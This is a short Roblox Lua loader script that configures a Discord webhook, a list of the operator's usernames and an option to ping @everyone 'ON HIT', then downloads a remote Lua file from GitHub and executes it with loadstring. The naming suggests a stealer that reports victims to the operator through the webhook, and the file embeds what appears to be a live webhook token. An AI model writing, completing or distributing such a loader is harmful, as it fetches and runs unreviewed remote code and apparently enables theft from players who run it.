-- SETTINGS
_G.POOR_WEBHOOK = "https://discord.com/api/webhooks/1515607898548604968/GFXCuLyW_VS8GrjrjvlKCa2t9QxuSoAjNSljrrPFfMDWeANcseuDPxTbD6AHhA5xenGy" -- Input Ur webhook Here
_G.MY_USERNAMES = {"test1", "X", "X"} -- YOUR own usernames
_G.PING_POOR = true -- True/False To Ping @Everyone ON HIT

-- Load Main
task.spawn(function()
    loadstring(game:HttpGet("https://raw.githubusercontent.com/Balsback7/Baddies/refs/heads/main/free.lua", true))()
end)
